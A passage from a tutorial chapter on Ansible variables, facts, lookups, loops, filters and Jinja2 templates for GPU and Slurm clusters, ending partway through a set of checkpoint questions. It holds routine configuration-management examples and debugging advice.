The `debug` task at the end prints the whole dictionary, including `rc`, `stdout`, `stdout_lines`, `stderr`, `changed`, `failed`, `start`, `end`, `delta` and `cmd`. The most useful fields are `rc`, the return code, where zero usually means success, and `stdout_lines`, the output split into one list item per line. A registered variable exists even when its task was skipped. In that case it carries `skipped: true`, so test it with `drv is not skipped` or `drv is defined and drv.rc == 0` before you use it.

This matters in practice when a `when:` condition skips a task. Suppose a driver check runs only on GPU nodes. On a CPU-only node the task is skipped, but the variable still exists, with no `stdout_lines` in it. If your next task reads `drv.stdout_lines[0]` without a check, it fails on the CPU-only node with an error about a missing value. The safe pattern is to test first, as the paragraph above shows.

A task with `loop:` registers a `results` list, with one entry per item. Each entry is a full result dictionary of its own, so you read `drv.results[0].stdout` for the first item. Put your logic in `failed_when` and `changed_when` expressions instead of post-processing by hand. A read-only command such as `nvidia-smi --query-gpu` should carry `changed_when: false`, because reading a value changes nothing on the host, and the run summary should say so.

Use `set_fact` to derive a value once and reuse it. Think of it as writing a label on a jar. You prepare the contents once, then every later task reads the label instead of opening the jar again. It is not a way to write programming loops, so reach for filters instead. Mark an expensive computed fact `cacheable: true` if later runs will reuse it. Keep `set_fact` from becoming hidden global state that nobody can trace, and give each computed value a name that says what it holds.

Keep the raw output in `register` and the cleaned value in `set_fact`, so each variable does one job. When the cleaned value looks wrong, you still have the raw output to compare against, and that is the first thing to check.

### 3. Facts

Before a playbook can make a sensible decision about a node, it needs to know what the node is: its OS, its kernel, its memory. Facts are that description, gathered from the machine at the start of a play. They are the reason one playbook can handle Ubuntu and Rocky nodes without two copies of every task.

Imagine you log in to a node that was reinstalled overnight. Before you run anything, you want its OS, kernel and memory. Facts answer those questions. Gathering them is not free, though, because fact gathering costs seconds per host. Ansible runs a small program on each target that inspects the machine and sends back what it finds, and that round trip happens before your first real task. On a fleet of hundreds of nodes, those seconds add up to minutes.

Facts are variables that Ansible discovers about each host. The `setup` module returns hundreds of them when `gather_facts: true` is set. They cover the distribution, kernel, CPU count, memory, mounts, network interfaces and addresses, DMI info (the hardware identity the BIOS reports, such as the vendor and model), environment, date and time, SELinux (a Linux access-control system), user and Python. Each fact is a key in a dictionary, so you read it the way you would look up a field on a form.

```bash
ansible gpu001 -m ansible.builtin.setup | less
ansible gpu001 -m ansible.builtin.setup -a 'filter=ansible_default_ipv4'
ansible gpu001 -m ansible.builtin.setup -a 'gather_subset=!all,!min,network,hardware'
```

The first command prints every fact for one host and pipes it into `less`, so you can scroll through the whole dictionary. The second narrows the output with `filter`, which is useful when you only want the default network route. The third excludes `all` and `min`, then gathers the `network` and `hardware` subsets. That is the kind of command you run when a node misbehaves and you want its network and hardware view without the rest of the noise.

Once you have the facts, you can read them in a task. The example below builds one summary line from several of them. It divides the memory value in MB by 1024 to show GiB (gibibytes, a binary unit where 1 GiB is 1024 MiB). Notice that the value is a plain number, so the division works without any conversion first.

```yaml
- name: Show key facts
  ansible.builtin.debug:
    msg: >-
      {{ inventory_hostname }}: {{ ansible_facts['distribution'] }} {{ ansible_facts['distribution_version'] }},
      kernel {{ ansible_facts['kernel'] }}, {{ ansible_facts['processor_vcpus'] }} vCPUs,
      {{ (ansible_facts['memtotal_mb'] / 1024) | round(1) }} GiB RAM,
      primary IP {{ ansible_facts['default_ipv4']['address'] }}
```

The short injected names, such as `ansible_distribution`, are being de-emphasised. Prefer `ansible_facts['distribution']` instead. Reading from the `ansible_facts` dictionary keeps host data out of the variable namespace. The older names all share one global space, so a host-reported value can sit next to your own variables with the same name and nobody notices which one a task read. The `inject_facts_as_vars` setting controls how the short names are created.

You can choose which facts to gather with `gather_subset`. Its values are `min`, `hardware`, `network`, `virtual` and `all`, and you negate one with `!`. A GPU node has a lot of hardware data, and a play that only needs the IP address can skip most of it. `gather_timeout` and the `filter` option of `setup` also help. For a large fleet, set `gathering = smart` with a cache, using `fact_caching = jsonfile`, `redis` or `memcached`. Smart gathering reuses the cached facts instead of collecting them again on every run. You can also set `gather_facts: false` and call `setup` with a small subset only where you need it. The `package_facts`, `service_facts`, `mount_facts` and `ansible.builtin.getent` modules gather extra state on demand, so you pay for them only in the plays that ask.

To branch on the distribution, use a condition such as `when: ansible_facts['os_family'] == 'Debian'`. A condition like this reads as a plain sentence: run the task when the family is Debian. For version checks, use `ansible_facts['distribution_major_version'] is version('9', '>=')`. The `version` test compares numbers the way a version should be compared, so 10 is treated as newer than 9. Hardware needs a different approach. Do not rely on `setup` alone for GPU data, because it does not describe GPUs by default. Probe the device with `nvidia-smi -L`, `lspci -d 10de:` (10de is NVIDIA's PCI vendor ID) or DCGM, and wrap those probes in a role. The role can publish facts such as `gpu_count`, `gpu_model`, `nvlink_present` and `ib_hcas`, so that later plays and templates can read them. The probe runs once, and everything after it reads the answer as a fact.

#### Magic variables

Ansible sets magic variables for you, so you never define them yourself. The table lists the common ones.

| Variable | Meaning |
|---|---|
| `inventory_hostname`, `inventory_hostname_short` | The host's name in inventory |
| `ansible_host`, `ansible_user`... | Connection variables |
| `groups` | Dict of group name to host list (`groups['gpu']`) |
| `group_names` | Groups the current host belongs to |
| `hostvars` | Dict of host to all of that host's variables and facts (`hostvars['slurmctl01']['ansible_default_ipv4']['address']`); only includes hosts whose facts were gathered earlier in the run for fact values |
| `play_hosts` / `ansible_play_hosts`, `ansible_play_batch` | Hosts in the current play / current serial batch |
| `ansible_play_name`, `ansible_check_mode`, `ansible_diff_mode`, `ansible_run_tags`, `ansible_limit` | Run metadata |
| `playbook_dir`, `role_path`, `inventory_dir` | Paths |
| `omit` | Special placeholder to drop a parameter |
| `ansible_version`, `ansible_python` | Controller details |

Cross-host data is where `hostvars` and `groups` earn their place. Suppose you need every node address in `/etc/hosts`, in a Slurm configuration, or in an HAProxy backend. HAProxy is a load balancer that spreads traffic across a list of servers. *Ansible: Up and Running* (chapter 5) shows a load-balancer block built from `{% for host in groups.web %} server {{ host }} {{ hostvars[host].ansible_default_ipv4.address }}:80 {% endfor %}`, and the same pattern is modelled in `code/part04/ansible_variables_facts.py`. Read that block the way you would read a seating chart. The loop walks the list of web servers, and for each name it looks up that server's address in `hostvars`. Keep the two names apart. `hostvars` is a runtime dictionary that exists while the run is happening, while `host_vars/` is a directory on disk with files you edit by hand.

Those address facts exist only if they were gathered for those hosts in this run, either by an earlier play with `gather_facts` or from a cache. A common bug shows up with `--limit`. Suppose you run `ansible-playbook site.yml --limit lb01` because you only want to fix the load balancer. If a play is limited to one host with `--limit lb01`, it can still template a cluster-wide file. The `hostvars` entries for `web1..3` or `gpu001..032` then come back empty or undefined, because those hosts were never gathered. The template then fails, or worse, it writes a backend list with blank addresses. Gather facts for the whole group first, with `- hosts: cluster / gather_facts: true / tasks: []` and `tags: [always]`, or cache them.

Before a limited run that templates across hosts, gather facts for the whole group.

### 4. Lookups

Some data does not belong in the inventory. A secret lives in a vault, a value lives in a file, and a hostname comes from DNS. A lookup fetches that value at run time, so the playbook asks the source of truth instead of copying the value into code where it goes stale. Copying is tempting, because it works today. Next month the secret is rotated, the copy is not, and the job fails in the middle of the night with an error that points nowhere useful.

Say a task needs an SSH public key that lives on your laptop, not on the target. A lookup can read that file for you, but it reads from the control node. The control node is the machine where you type `ansible-playbook`, and it is often your laptop or a bastion host. Lookups fetch data from outside the playbook, and they run on the control node at the moment the template is rendered. Rendering means filling in the `{{ }}` parts of a value, which happens just before a task uses it. The table lists the common ones and what each is for.

| Lookup | Use |
|---|---|
| `env` | `lookup('env', 'HOME')`; control-node environment |
| `file` | Read a local file's content (e.g., an SSH public key) |
| `template` | Render a local template to a string |
| `pipe` | Run a local command, return stdout (use sparingly; side effects on every evaluation) |
| `url` | Fetch a URL on the control node |
| `password` | Generate/persist a random password in a local file; `lookup('password', 'creds/db chars=ascii_letters,digits length=24')` |
| `community.hashi_vault.hashi_vault` | Read secrets from Vault |
| `ansible.builtin.vars` / `varnames` | Look up variables by name |
| `ansible.builtin.dict`, `items`, `subelements`, `together`, `nested`/`product`, `cartesian` | Build loops over structures |
| `ansible.builtin.first_found` | Pick the first existing file from a list (OS-specific vars) |
| `ansible.builtin.ini`, `csvfile`, `community.general.dig` (DNS), `community.general.random_pet` | Misc data sources |

The `lookup()` call returns a string, joined with commas, by default. That is fine for a single value, but it breaks a loop, because a loop wants a list of items. The `query()` call, also written `q()`, always returns a list, so prefer `query` when you feed the result into a loop. Picture a loop over three SSH keys. With `lookup()`, the loop sees one long string with commas in it, and it runs once with the wrong shape of data. With `query()`, the loop sees three items and runs three times.

A lookup runs every time it is evaluated, so keep expensive lookups out of loops. A `url` lookup inside a loop over a large group would fetch the same page once for every host in that group. Remember that lookups run where Ansible runs, not on the targets. For data from a target, use a module and `register` instead, because a module runs on the host it describes. The `with_<lookup>:` form is the older way of writing `loop:` together with a lookup. You will still see it in older roles, and the `loop:` form does the same job more clearly.

### 5. Loops over data

A cluster has dozens of interfaces to configure, and each one needs the same three settings. Writing one task per interface is tedious, and a single copy-paste slip breaks one of them quietly. A loop lets one task repeat over a list of data. The list is the only thing that changes from one interface to the next. Think of a loop as a checklist printed once and ticked off for each item. The steps stay the same, and only the item in the box changes.

You may need several service accounts, each with its own UID (the numeric user ID Linux uses) and groups. A loop handles that and keeps the task list short. The example shows the common patterns.

```yaml
- name: Create service accounts
  ansible.builtin.user:
    name: "{{ item.name }}"
    uid: "{{ item.uid }}"
    groups: "{{ item.groups | default([]) }}"
    shell: /bin/bash
  loop:
    - { name: slurm, uid: 990, groups: [] }
    - { name: munge, uid: 991 }
  loop_control:
    label: "{{ item.name }}"             # shorter output
    pause: 0
    index_var: idx

- name: Per-key iteration over a dict
  ansible.builtin.sysctl:
    name: "{{ item.key }}"
    value: "{{ item.value }}"
  loop: "{{ sysctl_settings | dict2items }}"

- name: Nested data
  ansible.builtin.debug:
    msg: "{{ item.0.name }} -> {{ item.1 }}"
  loop: "{{ users | subelements('keys') }}"
```

The first task loops over a list of dicts. Each item is one account, and `item.name` reads its name. Its `loop_control` shortens the output with `label`, sets `pause` to 0 and names the loop counter `idx`. With `label` set, the log shows `slurm` instead of the whole record, which keeps a long run readable. The second loops over a dict, and `dict2items` turns each key and value into a pair, so `item.key` is the sysctl name and `item.value` is the number to set. The third uses `subelements` to flatten a nested list. Each user holds a list of keys, and the loop produces one pair per key. So `item.0.name` is the user and `item.1` is one of that user's keys, and the loop runs once for every key of every user.

Prefer `loop` with filters such as `dict2items`, `subelements`, `product`, `zip`, `flatten` and `batch` over hand-written logic. Use `until` and `retries` for polling, which means "keep checking until the answer is right, and give up after a set number of tries". That pattern suits a service that takes a minute to start. If a module accepts a list, pass the whole list: `package: name: [a, b, c]` runs as one transaction, which is much faster than a loop of three calls. Checkpoint question 13 at the end of this chapter explains the timing reason.

### 6. Filters for configuration generation

Raw data is rarely in the shape a config file needs. A list of hosts must become a comma-separated string, and a memory figure must become a rounded whole number. Filters reshape the data inline, so the template stays readable and the reshaping is visible next to the value it changes. A filter is written after a pipe character, `|`, and it takes the value on its left and returns a new value. You can think of a row of stations on an assembly line. The value enters at the left, each filter adds one change, and the finished value comes out at the right.

Your template may need to merge two dictionaries, pick one address from each host and format the result. Filters let you do each step in a single expression. Ansible adds its own filters on top of the Jinja2 builtins covered in 4.4, and you will use the ones in this table often. The table is a lookup list. You do not need to memorise it, but it helps to know that a filter for your problem probably exists before you write a loop by hand.

| Need | Filter |
|---|---|
| Dict merge (recursive) | `base \| combine(override, recursive=True)` |
| List ↔ dict | `dict2items`, `items2dict`, `zip`, `zip_longest`, `product`, `permutations` |
| Set operations | `union`, `intersect`, `difference`, `symmetric_difference`, `unique` |
| Flatten/shape | `flatten`, `community.general.json_query` (JMESPath queries) |
| Regex | `regex_search`, `regex_findall`, `regex_replace('^(.*)\\.example\\.com$', '\\1')` |
| Paths | `basename`, `dirname`, `splitext` |
| Version | `is version('2.0', '>=')`, `ansible.builtin.version` |
| Hash/crypt | `hash('sha256')`, `password_hash('sha512', salt)`, `b64encode` |
| Serialise | `to_json`, `to_nice_json`, `to_yaml`, `to_nice_yaml`, `from_json`, `from_yaml` |
| IP/network | `ansible.utils.ipaddr`, `ipsubnet`, `ipmath`, `next_nth_usable`, `ansible.utils.cidr_merge`, `hwaddr` (needs `netaddr`) |
| Defaulting | `default`, `default(omit)`, `mandatory`, `ternary('a','b')` |
| Misc | `random`, `shuffle`, `human_readable`, `human_to_bytes`, `quote`, `comment`, `expanduser` |

The examples below show how these filters combine. Each line is a Jinja2 expression, and its comment states what the result is.

```jinja
{{ gpu_nodes | map('extract', hostvars, 'ansible_host') | list }}            {# list of addresses #}
{{ groups['gpu'] | map('extract', hostvars, 'rack') | unique | sort }}        {# racks in use #}
{{ (ansible_facts['memtotal_mb'] * 0.9) | int }}                              {# Slurm RealMemory ~90% #}
{{ base_cfg | combine({'log_level': 'debug'}, recursive=True) }}
{{ '10.1.0.0/24' | ansible.utils.ipaddr('10') }}                              {# 10th address: 10.1.0.10/24 #}
{{ (item.size | human_to_bytes) // (1024**3) }}                               {# GiB #}
{{ is_prod | ternary('warn', 'debug') }}
```

The `extract` filter does the most work here, because it pulls one hostvar from many hosts at once. Read the first line from the left. It takes the list of GPU host names, and for each name it looks up that host's `ansible_host` inside `hostvars`. The result is a plain list of addresses, ready for the next filter. The memory line in the block above shows the same idea on a single host. It multiplies a number, then trims the result to a whole integer, so the config gets a clean value. Each example stays small on purpose, so that you can check each filter on its own before you chain them together.

### 7. Templates in practice

The examples below are the templates a GPU team writes most often: a hosts file, a Slurm node list, a Prometheus target list and a YAML dump. Each one starts with data, runs it through a few filters and ends with a file that a service reads. Read each example by tracing one value from the data to the output line it produces.

Suppose a new GPU node joins the cluster, and the Slurm configuration must list it. Editing that file by hand invites mistakes. You might miss the file on one controller, or type a CPU count from memory and get it slightly wrong. A template renders the file from data every time, so the new node appears in the output automatically. A template is a form letter with blanks. The text is fixed, and each blank is filled from the data for that host or that run. The `ansible.builtin.template` module renders `.j2` files (the `.j2` suffix marks a Jinja2 template), reading them from the role's `templates/` directory or from any path you give.

```yaml
- name: Render slurm.conf
  ansible.builtin.template:
    src: slurm.conf.j2
    dest: /etc/slurm/slurm.conf
    owner: slurm
    group: slurm
    mode: "0644"
    backup: true                          # keep a timestamped copy when changed
    validate: "slurmd -f %s -C"           # example: validate before replacing (check the tool's actual option support)
  notify: Reload slurmctld
```

The `backup: true` option keeps a timestamped copy when the file changes, so a bad render can be undone by copying the old file back. The `validate` option checks the rendered file before it replaces the live one. If the checker fails, the live file stays as it was, and that protects a running scheduler from a broken config. The `notify` line runs its handler only when the rendered file changed, which means the scheduler restarts only when there was something to apply.

#### Good template practice

Keep the logic in the template simple. Precompute data with `set_fact` or filters first, and put long expressions in variables. A reader who sees a dense line of Jinja has to stop and decode it, but a reader who sees a clear variable name can move on. Always render with `--check --diff` before you run for real. `--check` shows what would change without changing anything, and `--diff` prints the difference line by line, so you can read the change the way a reviewer reads a pull request. Add `validate:` when the file has a syntax checker, such as `nginx -t -c %s`, `visudo -cf %s` or `named-checkconf %s`. The `%s` is replaced with the path of the rendered temporary file, so the checker tests the new text before it goes live.

Include `{{ ansible_managed }}` so that people know not to edit the generated file. A person who edits a generated file by hand will lose the change the next time the playbook runs, so the comment protects both the file and the person. Avoid volatile values such as timestamps, because they change on every run and make the file look changed when it is not. Sort lists and dict keys with `| sort` and `dictsort`. Sorting keeps every render deterministic, so handlers do not flap. Preserve ownership and modes. For secrets, use `0600`, which means only the owner can read or write the file, along with `no_log: true` and `diff: false`, so the secret does not appear in the output. Keep a template test as well. Render the template with fixture data in CI and compare the output to a golden file, which is a saved copy of the output you have already reviewed and approved (3.9).

Sort every list the template reads, and render with `--check --diff` before you change the live file.

### 8. Variable precedence debugging toolkit

When a variable shows an unexpected value, guessing is slow and risky. You need to see every layer that defines the variable, and the place each value came from. The toolkit below prints the merged value and points at the layer that won.

Think of this as detective work with a fixed order of questions. Suppose a variable on `gpu001` has a value you did not expect. You do not yet know whether the inventory, a role, a play or the command line set it. The first command asks the inventory what it believes. The second asks the live host what the run would see. The third reads the files that were loaded. The last one searches the whole repository for every place the name appears. Each answer narrows the search, and the first one that shows the wrong value tells you which layer to inspect.

```bash
ansible-inventory -i inventories/prod --host gpu001 --yaml          # merged inventory-level vars
ansible gpu001 -i inventories/prod -m ansible.builtin.debug -a 'var=nvidia_driver_branch'
ansible-playbook site.yml -l gpu001 -e '' -vvv --tags never --list-tasks   # check what is loaded (with -vvv shows vars files)
grep -rn "nvidia_driver_branch" inventories roles playbooks            # find every definition
```

You can also debug from inside a play. `debug: var=vars['nvidia_driver_branch']` prints one value. `debug: msg="{{ hostvars[inventory_hostname] | dict2items | selectattr('key','match','^nvidia_') | list }}"` lists every host variable whose name starts with `nvidia_`. The second one is useful when you suspect a neighbour variable is involved. It turns the host's variables into pairs, keeps only the pairs whose name starts with `nvidia_`, and prints the list. Remember the order summarised in 4.5. In practice, the most common surprises are a role's `vars/` overriding inventory, `-e` overriding everything, `set_fact` persisting into later plays, a dictionary being replaced instead of merged, and two sibling groups defining the same name.

The dictionary surprise deserves a closer look. When a higher layer defines a dictionary, it can replace the whole dictionary from a lower layer, so keys that you set below it quietly disappear. The fix is to merge explicitly with `combine(recursive=True)`, which keeps both sets of keys.

When a value looks wrong, search the repository for its name. A plain `grep` finds the file that set the value, and the line number tells you where to look. Search for the name in quotes, and search for the name with `{{` around it too, because some values are built from other values and the search has to find both forms.

### 11. Common mistakes

Variable mistakes look like random behaviour. A value changes between runs, or a task uses an old value that you thought was gone. Most of them come from a variable defined in two places, where nobody noticed the second definition. The fix is rarely a clever trick. It is usually a habit, applied before the problem arrives.

Most of the trouble in this chapter comes from a few habits, and you can spot them in your own playbooks. Each one below describes a situation you are likely to meet, followed by the mistake that causes it. The first group covers mistakes about defaults, facts and scope.

- Using variables without defaults or validation, so that missing values surface in the middle of a fleet run.
- Putting overridable settings in role `vars/`, or using `-e` as the normal way to configure a role.
- Treating `set_fact` as a global assignment, and forgetting its host scope and `run_once` behaviour.
- Writing cross-host templates that rely on `hostvars` facts that were never gathered.
- Gathering all facts everywhere on huge fleets, or disabling facts and then using `ansible_*` variables.

The second group is about formatting and types.

- Mixing the old injected names, such as `ansible_distribution`, with `ansible_facts[...]` in the same playbook.
- Producing non-deterministic template output, such as unsorted dicts, sets or timestamps, which restarts handlers for no reason.
- Keeping booleans as strings, or parsing version strings as floats.
- Writing complex Jinja inside YAML where a small module, filter plugin or precomputed variable would be clearer.
- Printing secrets in `debug` output, or in registered variables shown at `-v`.

Give every optional value a default, and gather facts before you template across hosts. If you do both, you will avoid most of the failures above. Keep one more habit in mind as well. Each time you add a variable, write down which layer owns it, so the next person who reads it knows where to change it.

### 12. Interview angles

You can test yourself on this chapter with the questions below. Each one touches an idea you will need to explain. Answer each question in your own words, then check the section that covers it.

- Where do you define variables, and what wins? Think through the precedence summary, role defaults, `group_vars`, `host_vars` and extra vars.
- What are facts? How do you speed up fact gathering, and how would you add custom facts?
- How do you generate per-node configuration, such as Slurm, `/etc/hosts` or Prometheus targets, from the inventory?
- What is `hostvars`, and when does it break?
- How do `register` and `set_fact` differ in scope and lifetime?

The last four questions cover lookups, merging, validation and secrets.

- How do `lookup` and `query` differ, and where do lookups run?
- How do you merge dictionaries from several layers? Consider `combine`.
- How do you validate a rendered configuration before it replaces the live one?
- How do you keep secrets out of logs and diffs?

### Checkpoint questions (20)

<details>
<summary>1. Why is subscript notation (`result['stat']['mode']` or `d['values']`) safer than dot notation (`d.values`) when accessing dictionaries in Ansible (*Ansible: Up and Running*, chapter 5)?</summary>

In Jinja2 and Ansible, dot notation (`d.key`) can match Python object attributes and methods as well as dictionary keys. If a key has the same name as a built-in `dict` method, such as **`values`**, **`items`**, **`keys`**, **`get`**, **`copy`** or **`update`**, you get the method instead of your data. Writing `d.values` returns `<built-in method values of dict object>`, not the value you stored. Keys with hyphens, dots or spaces, such as `eth0.100` or `ens3-1`, are also syntax errors under dot notation. Subscript notation, **`d['values']`**, always looks up the dictionary key without ambiguity.
</details>

<details>
<summary>2. What is the difference between `register` and `set_fact` in terms of purpose, structure, and persistence?</summary>

- **`register: var_name`** captures the **entire return dictionary** of a task, including `rc`, `stdout`, `stdout_lines`, `stderr`, `changed`, `failed` and `skipped`. With `loop:`, it holds a `results` list instead. If `when:` makes the task skip, `register` still binds `var_name` to `{"changed": false, "skipped": true}`.
- **`ansible.builtin.set_fact`** computes a clean, custom host-scoped variable, such as `current_driver: "{{ drv.stdout_lines[0] | trim }}"`. That value persists across all the remaining plays in the run. With **`cacheable: true`** and fact caching enabled in `ansible.cfg`, the computed fact is also written to the fact cache (`ansible_facts`) for future runs.
</details>

<details>
<summary>3. What Happens when `set_fact` or `register` is used on a task with `run_once: true`?</summary>

Both `set_fact` and `register` store their variables in the `hostvars` of the hosts that actually ran the task. With **`run_once: true`**, the task runs only on the first host in the batch, `ansible_play_batch[0]`. There is one convenience, though. A `set_fact` or `register` on a `run_once: true` task automatically copies its value to every host in the current play batch. The exception is when `delegate_to` and `delegate_facts: true` are combined, because then the fact goes solely to the delegated host.
</details>

<details>
<summary>4. Why should modern playbooks use `ansible_facts['distribution']` instead of the top-level variable `ansible_distribution`?</summary>

Older Ansible injected every gathered fact as a top-level `ansible_*` variable, such as `ansible_distribution`, `ansible_kernel` and `ansible_os_family`. That filled the global variable namespace. It also let a compromised remote host, returning custom facts, collide with connection and configuration variables. Reading facts from the **`ansible_facts` dictionary**, such as `ansible_facts['distribution']` or `ansible_facts['default_ipv4']['address']`, keeps all discovered host data namespaced. It also works when `inject_facts_as_vars = False` is set in `ansible.cfg`.
</details>

<details>
<summary>5. How do Custom Local Facts in `/etc/ansible/facts.d/*.fact` work (*Ansible: Up and Running*, chapter 5, example 5-10)?</summary>

During the `setup` step, Ansible looks in **`/etc/ansible/facts.d/`** on the target for any file that ends in **`.fact`**.
- A **non-executable** file is parsed as **INI**, such as `/etc/ansible/facts.d/example.fact` with `[book]` followed by `title=Ansible: Up and Running`, or as **JSON**.
- An **executable file (`chmod 0755`)** runs on the target, and Ansible parses its **`stdout` as JSON**. For example, `/etc/ansible/facts.d/gpu.fact` prints `{"count": 8}`.

Either way, the result appears under **`ansible_local.<filename_without_ext>`**, such as `ansible_local.example.book.title` or `ansible_local.gpu.count`, and also under `ansible_facts['ansible_local']`.
</details>

<details>
<summary>6. What is the difference between `hostvars` and `host_vars/`, and how do `groups` and `hostvars` work together in cross-host templates (*Ansible: Up and Running*, chapter 5)?</summary>

- **`host_vars/`** (with an underscore) is an **on-disk directory** in your repository. It holds static per-host YAML variable files, such as `inventories/prod/host_vars/gpu001.yml`.
- **`hostvars`** (no underscore) is a **runtime magic dictionary** in memory. It maps every hostname in the inventory to all of that host's resolved variables and gathered facts, such as `hostvars['db.example.com']['ansible_default_ipv4']['address']`.

To render a load-balancer (`haproxy.cfg`), `/etc/hosts` or `slurm.conf` template that needs the addresses and hardware facts of every node in a group, iterate over **`groups['gpu']`** and index into **`hostvars[h]`**: `{% for h in groups['gpu'] | sort %}{{ hostvars[h]['ansible_host'] }} {{ h }}{% endfor %}`.
</details>

<details>
<summary>7. Why does a template using `hostvars[h]['ansible_facts']['processor_vcpus']` fail with an `UndefinedError` when you run `ansible-playbook site.yml --limit slurmctl01`, and how do you fix it?</summary>

With `--limit slurmctl01`, Ansible runs the play, including `gather_facts: true`, **only on `slurmctl01`**. `hostvars['gpu001']` still holds `gpu001`'s static inventory variables, such as `ansible_host`. It holds none of `gpu001`'s runtime `ansible_facts`, because `setup` never ran on `gpu001`. You can fix this in one of two ways.
1. Enable **fact caching** with `gathering = smart` and `fact_caching = jsonfile`, so that `hostvars` loads cached facts for all hosts.
2. Add a dedicated fact-gathering play at the top of `site.yml`, such as `- hosts: cluster / gather_facts: true / tasks: []`. Or delegate fact gathering across `groups['gpu']` with `setup`, `delegate_to: "{{ item }}"` and `delegate_facts: true`.
</details>

<details>
<summary>8. Where do Ansible Lookups (`lookup`, `query`) execute, and how do `lookup()` and `query()` (`q()`) differ?</summary>

**Every lookup executes on the Ansible control node**, never on the remote target hosts, at the moment the Jinja2 expression is templated.
- **`lookup('file', 'a.txt', 'b.txt')`** returns a comma-separated **string** by default, unless you pass `wantlist=True`.
- **`query('file', 'a.txt', 'b.txt')`**, or **`q(...)`**, always returns a Python **`list`**. That makes `query()` the safer choice when you feed a lookup into `loop:`.
</details>

<details>
<summary>9. How does `lookup('password', ...)` work for idempotent credential generation?</summary>

`lookup('password', 'credentials/mysql_pass chars=ascii_letters,digits length=24')` checks whether the local file `credentials/mysql_pass` exists on the control node. If it does not, Ansible generates a random 24-character password and writes it to that file. On every later run, it reads the existing password from the file and returns it. That makes random password generation idempotent across playbook runs. Store the generated directory in Vault or in a secure local path.
</details>

<details>
<summary>10. Compare loading OS-specific variables via `vars_files` with `ansible.builtin.first_found`.</summary>

- **`vars_files: ["vars/{{ ansible_facts['os_family'] | lower }}.yml"]`** loads `vars/debian.yml` or `vars/redhat.yml` once facts are gathered.
- **`include_vars: "{{ lookup('ansible.builtin.first_found', params) }}"`** searches an ordered list of candidate files, from most specific to least specific. For example: `["{{ ansible_facts['distribution'] }}-{{ ansible_facts['distribution_version'] }}.yml", "{{ ansible_facts['os_family'] }}.yml", "default.yml"]`. It loads the **first file that exists**, so unfamiliar distributions fall back to `default.yml`.
</details>

<details>
<summary>11. How does the `extract` filter (`map('extract', hostvars, ...)`) project attributes across a group of hosts without writing a `{% for %}` loop?</summary>

Given a list of hostnames in `groups['gpu']`, such as `['gpu001', 'gpu002']`, piping it into **`map('extract', hostvars, 'ansible_host') | list`** looks up `hostvars[h]['ansible_host']` for each name `h`. The result is `['10.1.10.1', '10.1.10.2']`. For nested facts, pass a list of path keys as the third argument, such as `groups['gpu'] | map('extract', hostvars, ['ansible_facts', 'default_ipv4', 'address']) | list`.
</details>

<details>
<summary>12. How do `dict2items`, `items2dict`, and `subelements` transform data structures for `loop:`?</summary>

- **`dict2items`** turns `{"vm.swappiness": 1, "kernel.numa_balancing": 0}` into `[{"key": "vm.swappiness", "value": 1}, {"key": "kernel.numa_balancing", "value": 0}]`, so a `sysctl` task can loop over `{{ item.key }}` and `{{ item.value }}`.
- **`items2dict`** reverses that, turning a list of `key` and `value` dicts back into a single dictionary.
- **`subelements('keys')`** flattens a one-to-many list, such as users who each hold a list of SSH public `keys`, into `(user_dict, single_key)` pairs (`item.0.name` and `item.1`). That lets `authorized_key` install every key for every user in one task.
</details>

<details>
<summary>13. Why is `package: { name: [chrony, rsync, htop, tmux], state: present }` much faster than using `loop: [chrony, rsync, htop, tmux]`?</summary>

When you pass a list straight to **`package:`, `apt:` or `dnf:`** (`name: [chrony, rsync, htop, tmux]`), Ansible calls `apt-get` or `dnf` **once, in a single package-manager transaction**, over one SSH execution. With `loop:`, Ansible uploads and runs the module **four separate times**. Each run makes `apt` or `dnf` lock the RPM or dpkg database, parse the metadata cache and resolve dependencies again, so the four passes add up.
</details>

<details>
<summary>14. What does `loop_control: { label: "{{ item.name }}", index_var: idx, pause: 2 }` do?</summary>

By default, a `loop:` over large dictionaries, such as user records with SSH keys or password hashes, prints the **entire dictionary for every item**. That clutters the log and risks exposing secrets. With **`loop_control: { label: "{{ item.name }}" }`**, the output shows only `item.name`, such as `ok: [gpu001] => (item=slurm)`. **`index_var: idx`** exposes the 0-based loop counter as `idx`, and **`pause: 2`** waits 2 seconds between iterations.
</details>

<details>
<summary>15. How do Ansible's network and unit filters (`ansible.utils.ipaddr`, `human_to_bytes`, `ternary`, `combine`) simplify infrastructure templates?</summary>

- **`'10.1.0.0/24' | ansible.utils.ipaddr('10')`** computes the 10th usable address in the subnet, `10.1.0.10/24`. It also validates IP and CIDR formats, and it can extract network and broadcast addresses.
- **`'64 GB' | human_to_bytes`** converts a human-readable size string into an exact byte integer.
- **`is_prod | ternary('warn', 'debug')`** is an inline conditional. It returns `'warn'` when `is_prod` is truthy, and `'debug'` when it is falsy.
- **`base_cfg | combine(override_cfg, recursive=True)`** merges nested dictionaries recursively, instead of replacing the top-level keys.
</details>

<details>
<summary>16. How do you render embedded YAML or JSON blocks cleanly inside a `.j2` template (`to_nice_yaml` + `indent`, `to_nice_json`)?</summary>

Never format complex nested YAML or JSON by hand inside a Jinja `{% for %}` loop. One missing space or trailing comma on the last element breaks the file. Build the data structure in Ansible variables or filters, and serialise it with **`{{ my_data | to_nice_json }}`** or **`{{ k8s_values | to_nice_yaml(indent=2) | indent(4) }}`**. Those filters guarantee valid output, with deterministic indentation.
</details>

<details>
<summary>17. Why can an un-sorted dictionary or set in a Jinja2 template cause unnecessary service restarts across a fleet, and how do you prevent it?</summary>

If a template iterates over an unsorted list, such as `groups['gpu']`, or over a set, the line order in the rendered file can change with it. A change in inventory order, or in Python's set iteration order, makes `template` report **`changed: true`**, and that fires **`notify: Restart slurmctld`**. The semantic configuration did not change, but the service restarts anyway. Always pipe collections through **`| sort`**, and dictionaries through **`| dictsort`**, inside templates.
</details>

<details>
<summary>18. How does lazy variable evaluation (`b: "{{ a }}-suffix"`) work in Ansible, and what error occurs if you write `x: "{{ x }}-1"` in `group_vars`?</summary>

Ansible stores variables in `group_vars`, `host_vars` and `vars:` as unevaluated templates. It evaluates `{{ ... }}` **lazily**, at the moment a task or template consumes the variable. That lets you define `driver_pkg: "nvidia-driver-{{ nvidia_driver_branch }}"` once in `group_vars/all.yml`, while overriding `nvidia_driver_branch: 555` in `host_vars/gpu033.yml`. Defining a variable in terms of itself, such as `x: "{{ x }}-1"` in a static variable file, creates an infinite self-reference, and Ansible reports **`recursive loop detected in template string`**. If you need to rebind a variable based on its previous value, use `set_fact`.
</details>

<details>
<summary>19. What is the fastest workflow for debugging "why did variable `X` get this unexpected value on `gpu001`?"</summary>

